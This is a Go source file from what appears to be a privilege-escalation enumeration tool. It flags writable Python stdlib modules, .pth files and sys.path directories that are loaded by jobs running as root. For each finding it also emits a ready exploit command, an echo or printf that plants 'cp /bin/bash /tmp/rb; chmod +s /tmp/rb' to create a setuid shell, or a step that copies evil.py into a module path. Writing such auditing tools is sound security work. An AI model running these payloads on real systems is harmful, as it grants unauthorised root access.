package probe

// Interpreter library-path hijacking (OSCP cluster 4): a privileged job that runs
// a Python script loads modules the actor can tamper with. Three concrete, live-
// verified vectors:
//
//   - a writable module FILE on the interpreter's real sys.path (the stdlib copy
//     an "import" resolves to). FriendZone: /usr/lib/python2.7/os.py; Symfonos 3:
//     /usr/lib/python2.7/ftplib.py. Writing it runs code as the job's user on the
//     next run. Verified on python 2.7.12 and 3.12.16.
//   - a writable .pth file in a site directory. site.py runs any .pth line that
//     begins with "import ..." at interpreter startup, regardless of what the
//     script imports. Verified on both VMs.
//   - a writable sys.path DIRECTORY (stdlib or site): the actor plants a .pth or a
//     shadowing module. Narrowed to real create-access by the usual reachability.
//
// Version dependence (verified live): CPython 3.11 deep-froze the startup modules
// (os, site, codecs, abc, stat, posixpath, genericpath, io, importlib, ...). On
// 3.11+ their .py on disk is NOT loaded — the frozen bytecode is — so writing
// /usr/lib64/python3.12/os.py is inert and must NOT be reported. On python 2 and
// 3.0-3.10 those files ARE loaded. pythonFrozenIn311Plus + the version gate encode
// this so the verdict follows the detected version rather than assuming.
//
// Deliberately NOT reported here (see LESSONS-LEARNED and the T-07/T-08/T-22 docs):
//   - The writable script DIRECTORY (sys.path[0]). Creating <module>.py there is a
//     strictly weaker version of replacing the script itself, which the existing
//     ReplaceableFor finding already reports; and it cannot shadow a module already
//     loaded at startup (verified: a planted os.py in the script dir never ran).
//   - Perl @INC / Ruby $LOAD_PATH: out of scope for this pass.

import (
	"os"
	"path"
	"regexp"
	"sort"
	"strings"
)

// pythonFamilies are the interpreter basenames (version suffix stripped) this file
// recognises as CPython.
func isPythonInterpreter(base string) bool {
	base = strings.TrimPrefix(base, "-")
	return base == "python" || strings.HasPrefix(base, "python2") || strings.HasPrefix(base, "python3")
}

// pythonStartupModules are stdlib modules CPython loads during interpreter startup
// regardless of the script, so a writable copy runs even when the script does not
// textually import them. All are in pythonFrozenIn311Plus, so they are reported
// only on python < 3.11 / python 2, where they are file-based (verified).
var pythonStartupModules = []string{"os", "site", "codecs", "abc", "stat", "posixpath", "genericpath"}

// pythonFrozenIn311Plus are the top-level modules CPython 3.11 and later deep-freeze
// into the executable. On those versions the on-disk .py is not executed, so writing
// it is inert and must not be reported (verified: os.py edit had no effect on 3.12).
var pythonFrozenIn311Plus = map[string]bool{
	"abc": true, "codecs": true, "io": true, "os": true, "site": true,
	"stat": true, "posixpath": true, "genericpath": true, "ntpath": true,
	"zipimport": true, "importlib": true, "_collections_abc": true, "_sitebuiltins": true,
}

var pyVersionBase = regexp.MustCompile(`^python([23])\.([0-9]+)$`)
var moduleNameRe = regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_]*$`)

// pythonVersion determines the CPython major.minor of an interpreter named by a job
// (an absolute path, or a bare name resolved through the standard bin directories and
// any symlinks). ok is false when the minor version cannot be pinned down — the
// caller then reports nothing rather than guessing a sys.path layout.
func (t Target) pythonVersion(interpreter string) (major, minor int, ok bool) {
	base := strings.TrimPrefix(path.Base(interpreter), "-")
	if m := pyVersionBase.FindStringSubmatch(base); m != nil {
		return atoi(m[1]), atoi(m[2]), true
	}
	// Resolve a bare or unversioned name to a real file and follow symlinks until the
	// basename carries the version (python3 -> python3.12).
	candidates := []string{interpreter}
	if !strings.HasPrefix(interpreter, "/") {
		candidates = []string{"/usr/local/bin/" + base, "/usr/bin/" + base, "/bin/" + base}
	}
	for _, start := range candidates {
		cur := start
		for hops := 0; hops < 40; hops++ {
			b := strings.TrimPrefix(path.Base(cur), "-")
			if m := pyVersionBase.FindStringSubmatch(b); m != nil {
				return atoi(m[1]), atoi(m[2]), true
			}
			link, err := os.Readlink(t.Path(cur))
			if err != nil {
				break
			}
			if strings.HasPrefix(link, "/") {
				cur = link
			} else {
				cur = path.Join(path.Dir(cur), link)
			}
		}
	}
	return 0, 0, false
}

func atoi(s string) int {
	n := 0
	for _, r := range s {
		if r < '0' || r > '9' {
			return n
		}
		n = n*10 + int(r-'0')
	}
	return n
}

// pythonStdlibDir returns the stdlib directory for version X.Y — the one holding
// os.py, which is present as a real file on every build (even when frozen). "" when
// none of the standard locations has it.
func (t Target) pythonStdlibDir(major, minor int) string {
	ver := itoa(major) + "." + itoa(minor)
	for _, libdir := range []string{"/usr/lib", "/usr/lib64", "/usr/local/lib", "/usr/local/lib64"} {
		dir := libdir + "/python" + ver
		if t.Exists(dir + "/os.py") {
			return dir
		}
	}
	return ""
}

// pythonSiteDirs lists the existing site/dist-packages directories for version X.Y
// (where .pth files are processed and third-party modules are planted). Order is not
// relied on: every entry is treated as processed at startup.
func (t Target) pythonSiteDirs(major, minor int) []string {
	ver := itoa(major) + "." + itoa(minor)
	cands := []string{
		"/usr/local/lib/python" + ver + "/dist-packages",
		"/usr/local/lib/python" + ver + "/site-packages",
		"/usr/local/lib64/python" + ver + "/site-packages",
		"/usr/lib/python" + ver + "/dist-packages",
		"/usr/lib/python" + ver + "/site-packages",
		"/usr/lib64/python" + ver + "/site-packages",
	}
	if major == 3 {
		cands = append(cands,
			"/usr/local/lib/python3/dist-packages",
			"/usr/lib/python3/dist-packages")
	}
	var out []string
	seen := map[string]bool{}
	for _, d := range cands {
		if seen[d] || !t.Exists(d) {
			continue
		}
		if perm, err := t.Stat(d); err == nil && perm.IsDir {
			seen[d] = true
			out = append(out, d)
		}
	}
	return out
}

func itoa(n int) string {
	if n == 0 {
		return "0"
	}
	var b [20]byte
	i := len(b)
	for n > 0 {
		i--
		b[i] = byte('0' + n%10)
		n /= 10
	}
	return string(b[i:])
}

// ParsePythonImports returns the sorted, unique top-level module names imported by
// top-level (column-0) import statements in a Python script. "import a.b, c as d"
// yields a and c; "from x.y import z" yields x; relative imports (from . import x)
// and __future__ are ignored. Only unindented lines are read, so imports inside
// functions, try/except or conditionals are skipped (bounds work; a missed import
// is a missed finding, never a false one).
func ParsePythonImports(body string) []string {
	seen := map[string]bool{}
	var out []string
	add := func(spec string) {
		spec = strings.TrimSpace(stripPyComment(spec))
		if i := strings.Index(spec, " as "); i >= 0 {
			spec = spec[:i]
		}
		top := strings.TrimSpace(spec)
		if i := strings.IndexByte(top, '.'); i >= 0 {
			top = top[:i]
		}
		top = strings.TrimSpace(top)
		if top == "" || top == "__future__" || !moduleNameRe.MatchString(top) {
			return
		}
		if !seen[top] {
			seen[top] = true
			out = append(out, top)
		}
	}
	for _, raw := range strings.Split(body, "\n") {
		if raw == "" || raw[0] == ' ' || raw[0] == '\t' {
			continue // indented: not a top-level statement
		}
		line := strings.TrimSpace(raw)
		if rest := afterKeyword(line, "import"); rest != "" {
			for _, part := range strings.Split(rest, ",") {
				add(part)
			}
			continue
		}
		if rest := afterKeyword(line, "from"); rest != "" {
			if strings.HasPrefix(strings.TrimSpace(rest), ".") {
				continue // relative import
			}
			if i := strings.Index(rest, " import "); i >= 0 {
				add(rest[:i])
			}
		}
	}
	sort.Strings(out)
	return out
}

// afterKeyword returns the remainder of line after a leading "kw " (keyword followed
// by whitespace), or "" when line does not start with that keyword.
func afterKeyword(line, kw string) string {
	if !strings.HasPrefix(line, kw) {
		return ""
	}
	rest := line[len(kw):]
	if rest == "" || (rest[0] != ' ' && rest[0] != '\t') {
		return ""
	}
	return strings.TrimSpace(rest)
}

// stripPyComment drops a trailing "# ..." comment. Python module/import lines do not
// contain quoted "#", so a plain cut is safe here.
func stripPyComment(s string) string {
	if i := strings.IndexByte(s, '#'); i >= 0 {
		return s[:i]
	}
	return s
}

// PythonHijackFindings reports the interpreter library-path escalations available to
// a job that runs a Python script as victim:
//
//   - writable stdlib module files the interpreter loads (the script's own top-level
//     imports plus the startup set), skipping modules frozen on the detected version;
//   - writable .pth files in the interpreter's site directories;
//   - writable sys.path directories (stdlib or site) where a .pth or module can be
//     planted.
//
// interpreter is the python program the job invokes (path or bare name); scriptPath
// is the script it runs (read here for its imports; "" or unreadable still yields the
// startup-set and directory/.pth findings, which do not depend on the script);
// ctx is a short phrase naming the job for the effect line (e.g.
// "run by a cron job as root (/etc/cron.d/x)"). Returns nil when the interpreter is
// not CPython or its version cannot be pinned down.
func (t Target) PythonHijackFindings(interpreter, scriptPath, victim, ctx string) []Finding {
	if !isPythonInterpreter(path.Base(interpreter)) {
		return nil
	}
	major, minor, ok := t.pythonVersion(interpreter)
	if !ok {
		return nil // version undetermined: do not guess a sys.path layout
	}
	stdlib := t.pythonStdlibDir(major, minor)
	if stdlib == "" {
		return nil
	}
	frozen := major == 3 && minor >= 11
	ver := itoa(major) + "." + itoa(minor)

	var findings []Finding

	// (1) Writable stdlib module files the interpreter actually loads.
	modules := map[string]bool{}
	for _, m := range pythonStartupModules {
		modules[m] = true
	}
	if scriptPath != "" {
		if body, err := t.Read(scriptPath); err == nil {
			for _, m := range ParsePythonImports(body) {
				modules[m] = true
			}
		}
	}
	names := make([]string, 0, len(modules))
	for m := range modules {
		names = append(names, m)
	}
	sort.Strings(names)
	for _, m := range names {
		if frozen && pythonFrozenIn311Plus[m] {
			continue // deep-frozen on this version: the on-disk .py is not loaded
		}
		file := t.pythonModuleFile(stdlib, m)
		if file == "" {
			continue
		}
		perm, isFile, _ := t.StatFile(file)
		if !isFile {
			continue
		}
		effect := "is the Python " + ver + " stdlib module '" + m + "' loaded when " + ctx + "; planted code runs as " + victim
		if f, w := t.WritableFor(perm, victim, effect); w {
			f.Exploit = "echo 'import os; os.system(\"cp /bin/bash /tmp/rb; chmod +s /tmp/rb\")' >> " + file + "   # runs as " + victim + " when the python job next runs"
			findings = append(findings, f)
		}
	}

	// (2) Writable .pth files, and (3) writable sys.path directories.
	sysDirs := append([]string{stdlib}, t.pythonSiteDirs(major, minor)...)
	seenDir := map[string]bool{}
	for _, dir := range sysDirs {
		if seenDir[dir] {
			continue
		}
		seenDir[dir] = true
		isSite := dir != stdlib
		if isSite {
			for _, e := range t.Entries(dir) {
				if e.IsDir() || !strings.HasSuffix(e.Name(), ".pth") {
					continue
				}
				pth := path.Join(dir, e.Name())
				perm, isFile, _ := t.StatFile(pth)
				if !isFile {
					continue
				}
				effect := "is a Python .pth file processed at interpreter startup when " + ctx + "; a line beginning 'import' runs as " + victim
				if f, w := t.WritableFor(perm, victim, effect); w {
					f.Exploit = "echo 'import os; os.system(\"cp /bin/bash /tmp/rb; chmod +s /tmp/rb\")' >> " + pth + "   # .pth import line; runs as " + victim + " on next python start"
					findings = append(findings, f)
				}
			}
		}
		what := "stdlib directory"
		plant := "a shadowing module"
		if isSite {
			what = "site directory"
			plant = "a .pth or module"
		}
		effect := "is a Python " + ver + " " + what + " on the sys.path used when " + ctx + "; plant " + plant + " to run code as " + victim
		if f, w := t.CanCreateIn(dir, victim, effect); w {
			cmd := "printf 'import os; os.system(\"cp /bin/bash /tmp/rb; chmod +s /tmp/rb\")\\n' > " + dir + "/val.pth   # runs as " + victim + " on next python start"
			if !isSite {
				cmd = "cp /path/to/evil.py " + dir + "/<imported-module>.py   # runs as " + victim + " when the script imports it"
			}
			f.Exploit = cmd
			findings = append(findings, f)
		}
	}
	return findings
}

// pythonModuleFile returns the file a top-level module name resolves to inside the
// stdlib directory: <mod>.py or the package <mod>/__init__.py, "" when neither
// exists. C-extension (.so) modules are not returned — they cannot be planted as a
// writable script in the common case and are usually root-owned.
func (t Target) pythonModuleFile(stdlib, module string) string {
	if f := path.Join(stdlib, module+".py"); t.Exists(f) {
		return f
	}
	if f := path.Join(stdlib, module, "__init__.py"); t.Exists(f) {
		return f
	}
	return ""
}
